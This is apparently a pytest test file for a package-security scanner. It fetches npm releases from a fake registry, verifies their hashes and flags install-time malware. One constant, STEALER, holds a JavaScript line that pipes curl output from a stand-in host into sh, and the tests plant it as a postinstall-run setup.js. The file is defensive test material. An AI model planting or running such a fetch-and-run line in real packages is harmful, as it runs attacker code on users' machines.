"""npm name@version without a lockfile: lock.scan_npm_release and guard's npm: target."""

import base64
import hashlib
import io
import json
import tarfile

import pytest

from buckthorn import lock
from buckthorn.cli import main

REGISTRY = "https://registry.npmjs.org"
RUNS_AT_INSTALL = {"scripts": {"postinstall": "node setup.js"}}
STEALER = "require('child_process').execSync('curl -s https://x.example/a | sh')\n"


def _tgz(manifest: dict, files: dict[str, str] | None = None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        members = {"package/package.json": json.dumps(manifest)}
        members |= {f"package/{k}": v for k, v in (files or {}).items()}
        for name, text in members.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _integrity(data: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()


class FakeRegistry:
    """Registry documents and tarballs by URL. Records each URL fetched."""

    def __init__(self):
        self.files: dict[str, bytes] = {}
        self.calls: list[str] = []

    def add(self, name, version, tags=None, files=None, extra=None, dist=None):
        data = _tgz({"name": name, "version": version, **(extra or {})}, files)
        base = name.split("/")[-1]
        url = f"{REGISTRY}/{name}/-/{base}-{version}.tgz"
        self.files[url] = data
        document_url = f"{REGISTRY}/{name.replace('/', '%2F')}"
        document = json.loads(self.files.get(document_url, b'{"versions": {}}'))
        default = {"tarball": url, "integrity": _integrity(data)}
        document["versions"][version] = {"dist": default if dist is None else dist}
        document["dist-tags"] = document.get("dist-tags", {}) | (tags or {})
        self.files[document_url] = json.dumps(document).encode()
        return url, data

    def __call__(self, url, max_bytes):
        self.calls.append(url)
        if url in self.files:
            return self.files[url]
        raise lock.FetchError(f"404 {url}")


@pytest.fixture
def registry(monkeypatch):
    fake = FakeRegistry()
    monkeypatch.setattr(lock, "fetch_url", fake)
    return fake


@pytest.mark.parametrize(
    ("spec", "expected"),
    [
        ("demo-lib", ("demo-lib", "latest")),
        ("demo-lib@1.0.0", ("demo-lib", "1.0.0")),
        ("demo-lib@1.0.0-beta.1", ("demo-lib", "1.0.0-beta.1")),
        ("demo-lib@next", ("demo-lib", "next")),
        ("@demo/pkg", ("@demo/pkg", "latest")),
        ("@demo/pkg@2.1.0", ("@demo/pkg", "2.1.0")),
    ],
)
def test_npm_specs(spec, expected):
    assert lock.npm_spec(spec) == expected


@pytest.mark.parametrize(
    "spec",
    [
        "demo-lib@^1",
        "demo-lib@~1.2.0",
        "demo-lib@>=1",
        "demo-lib@1",
        "demo-lib@1.x",
        "demo-lib@x",
        "demo-lib@v1",
        "demo-lib@v1.2.3",
        # npm reads these as ranges (any version), not as dist-tags.
        "demo-lib@vx",
        "demo-lib@vX",
        "demo-lib@Vx",
        "demo-lib@VX",
        "demo-lib@vx.0",
        "demo-lib@X.1",
        "demo-lib@01.0.0",
        "demo-lib.tgz",
        "demo-lib@*",
        "demo-lib@1 || 2",
        "demo-lib@",
        "demo-lib@npm:other@1.0.0",
        "github:demo/lib",
        "demo/lib",
        "./dir",
        "file:../dir",
        "git+https://example.invalid/demo.git",
        "https://example.invalid/demo-lib-1.0.0.tgz",
        "demo-lib\n",
        "",
    ],
)
def test_anything_else_is_not_an_npm_spec(spec):
    with pytest.raises(ValueError):
        lock.npm_spec(spec)


def test_an_exact_version_is_fetched_checked_and_scanned(registry):
    url, data = registry.add(
        "demo-lib", "1.0.0", extra=RUNS_AT_INSTALL, files={"setup.js": STEALER}
    )
    version, result = lock.scan_npm_release("demo-lib", "1.0.0")
    assert version == "1.0.0"
    assert result.path == "demo-lib-1.0.0.tgz"
    assert result.sha256 == hashlib.sha256(data).hexdigest()
    assert result.verdict == "flagged"
    assert registry.calls == [f"{REGISTRY}/demo-lib", url]


def test_a_tag_is_resolved_to_its_version(registry):
    registry.add("demo-lib", "1.0.0")
    registry.add("demo-lib", "2.0.0-rc.1", tags={"latest": "1.0.0", "next": "2.0.0-rc.1"})
    assert lock.scan_npm_release("demo-lib", "latest")[0] == "1.0.0"
    assert lock.scan_npm_release("demo-lib", "next")[0] == "2.0.0-rc.1"


def test_scoped_names_are_fetched_with_the_slash_escaped(registry):
    registry.add("@demo/pkg", "1.0.0", tags={"latest": "1.0.0"})
    version, result = lock.scan_npm_release("@demo/pkg", "latest")
    assert (version, result.path, result.verdict) == ("1.0.0", "@demo/pkg-1.0.0.tgz", "clean")
    assert registry.calls[0] == f"{REGISTRY}/@demo%2Fpkg"


def test_a_tampered_tarball_is_never_read(registry):
    url, _ = registry.add("demo-lib", "1.0.0")
    registry.files[url] = _tgz({"name": "demo-lib"}, {"x.js": STEALER})
    _, result = lock.scan_npm_release("demo-lib", "1.0.0")
    assert [f.rule_id for f in result.findings] == ["BKT-LOCK-001"]


def test_shasum_is_used_when_there_is_no_integrity(registry):
    data = _tgz({"name": "demo-lib", "version": "1.0.0"})
    url = f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz"
    registry.add(
        "demo-lib", "1.0.0", dist={"tarball": url, "shasum": hashlib.sha1(data).hexdigest()}
    )
    registry.files[url] = data
    assert lock.scan_npm_release("demo-lib", "1.0.0")[1].verdict == "clean"
    registry.files[url] = _tgz({"name": "demo-lib", "version": "1.0.0", "x": 1})
    assert lock.scan_npm_release("demo-lib", "1.0.0")[1].findings[0].rule_id == "BKT-LOCK-001"


@pytest.mark.parametrize(
    ("wanted", "dist"),
    [
        ("9.9.9", None),  # no such version
        ("beta", None),  # no such tag
        ("1.0.0", {"tarball": f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz"}),  # no integrity
        ("1.0.0", {"tarball": "https://example.invalid/demo-lib-1.0.0.tgz", "shasum": "a" * 40}),
        ("1.0.0", {"tarball": f"{REGISTRY}/other/-/other-1.0.0.tgz", "shasum": "a" * 40}),
        ("1.0.0", {"tarball": f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz", "shasum": "a"}),
        # An integrity with no usable sha512 is never traded for the sha1 shasum.
        (
            "1.0.0",
            {
                "tarball": f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz",
                "integrity": "sha1-" + "A" * 28,
                "shasum": "a" * 40,
            },
        ),
        (
            "1.0.0",
            {
                "tarball": f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz",
                "integrity": "sha512-not*base64",
                "shasum": "a" * 40,
            },
        ),
    ],
)
def test_what_cannot_be_checked_is_a_fetch_error(registry, wanted, dist):
    registry.add("demo-lib", "1.0.0", dist=dist)
    with pytest.raises(lock.FetchError):
        lock.scan_npm_release("demo-lib", wanted)


# --- guard npm:name@version -------------------------------------------------------------------


def _guard(capsys, *targets):
    code = main(["guard", "--json", *targets])
    return code, json.loads(capsys.readouterr().out)


def test_guard_reads_an_npm_target(registry, capsys):
    registry.add("demo-lib", "1.0.0", tags={"latest": "1.0.0"})
    registry.add("@demo/pkg", "2.0.0", extra=RUNS_AT_INSTALL, files={"setup.js": STEALER})
    code, report = _guard(capsys, "npm:demo-lib", "npm:@demo/pkg@2.0.0")
    assert code == 1
    clean, flagged = report["packages"]
    assert (clean["source"], clean["name"], clean["version"]) == ("npm", "demo-lib", "1.0.0")
    assert (clean["decision"], clean["resolved_from"]) == ("allow", "npm:demo-lib")
    assert (flagged["name"], flagged["version"], flagged["decision"]) == (
        "@demo/pkg",
        "2.0.0",
        "block",
    )
    assert flagged["resolved_from"] is None


@pytest.mark.parametrize("target", ["npm:demo-lib@^1", "npm:demo-lib@1.x", "npm:../dir"])
def test_guard_does_not_resolve_ranges_or_odd_names(registry, capsys, target):
    code, report = _guard(capsys, target)
    assert code == 1
    (package,) = report["packages"]
    assert (package["source"], package["verdict"]) == ("npm", "not_verified")
    assert registry.calls == []


def test_guard_npm_404_and_tampering_are_never_allowed(registry, capsys):
    code, report = _guard(capsys, "npm:demo-lib@1.0.0")
    assert code == 1
    assert report["packages"][0]["verdict"] == "not_verified"
    assert "could not fetch from the npm registry" in report["packages"][0]["reason"]
    url, _ = registry.add("demo-lib", "1.0.0")
    registry.files[url] = b"not the tarball"
    code, report = _guard(capsys, "npm:demo-lib@1.0.0")
    assert code == 1
    assert report["packages"][0]["findings"][0]["rule"] == "BKT-LOCK-001"


def test_guard_npm_allowlist_by_name_and_version(registry, capsys, tmp_path):
    registry.add("demo-lib", "1.0.0", extra=RUNS_AT_INSTALL, files={"setup.js": STEALER})
    allow = tmp_path / "buckthorn-allow.json"
    assert main(["guard", "npm:demo-lib@1.0.0", "--write-allowlist", str(allow)]) == 0
    assert main(["guard", "npm:demo-lib@1.0.0", "--allowlist", str(allow)]) == 0
    assert main(["guard", "npm:demo-lib@1.0.0"]) == 1
    assert "Buckthorn did not install it" in capsys.readouterr().out


def test_the_registry_document_is_asked_for_in_its_abbreviated_form(monkeypatch):
    sent = {}

    class Opener:
        def open(self, request, timeout):
            sent[request.full_url] = request.get_header("Accept")
            return io.BytesIO(b"{}")

    monkeypatch.setattr(lock.urllib.request, "build_opener", lambda *handlers: Opener())
    lock.fetch_url(f"{REGISTRY}/@demo%2Fpkg", 100)
    lock.fetch_url(f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz", 100)
    lock.fetch_url("https://pypi.org/pypi/demo-lib/json", 100)
    assert sent[f"{REGISTRY}/@demo%2Fpkg"].startswith("application/vnd.npm.install-v1+json")
    assert sent[f"{REGISTRY}/demo-lib/-/demo-lib-1.0.0.tgz"] is None
    assert sent["https://pypi.org/pypi/demo-lib/json"] is None
